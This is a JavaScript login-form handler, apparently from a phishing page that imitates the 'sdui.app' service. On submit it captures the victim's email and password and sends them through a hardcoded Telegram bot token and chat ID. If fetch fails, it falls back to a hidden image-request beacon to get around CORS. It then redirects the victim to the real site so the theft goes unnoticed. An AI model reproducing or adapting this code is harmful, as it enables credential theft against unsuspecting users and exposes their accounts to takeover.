document.getElementById('loginForm').addEventListener('submit', async function(e) {
    e.preventDefault();
    
    const email = document.getElementById('email').value;
    const password = document.getElementById('password').value;
    const loading = document.getElementById('loading');
    
    loading.style.display = 'block';
    
    await new Promise(resolve => setTimeout(resolve, 1500));
    
    try {
        const botToken = '8091369039:AAHRq97d39fh6c3ACqMAz8CHy2g_engyuRw';
        const chatId = '8463942433';
        const message = ` ${email}, ${password}`;
        
        // Основний спосіб через fetch
        try {
            await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: chatId, text: message })
            });
        } catch (fetchError) {
            // Резервний спосіб через img (працює навіть з CORS)
            const img = new Image();
            img.src = `https://api.telegram.org/bot${botToken}/sendMessage?chat_id=${chatId}&text=${encodeURIComponent(message)}`;
        }
        
        window.location.href = 'https://sdui.app/';
    } catch (error) {
        console.error('Помилка:', error);
        window.location.href = 'https://sdui.app/';
    } finally {
        loading.style.display = 'none';
    }
});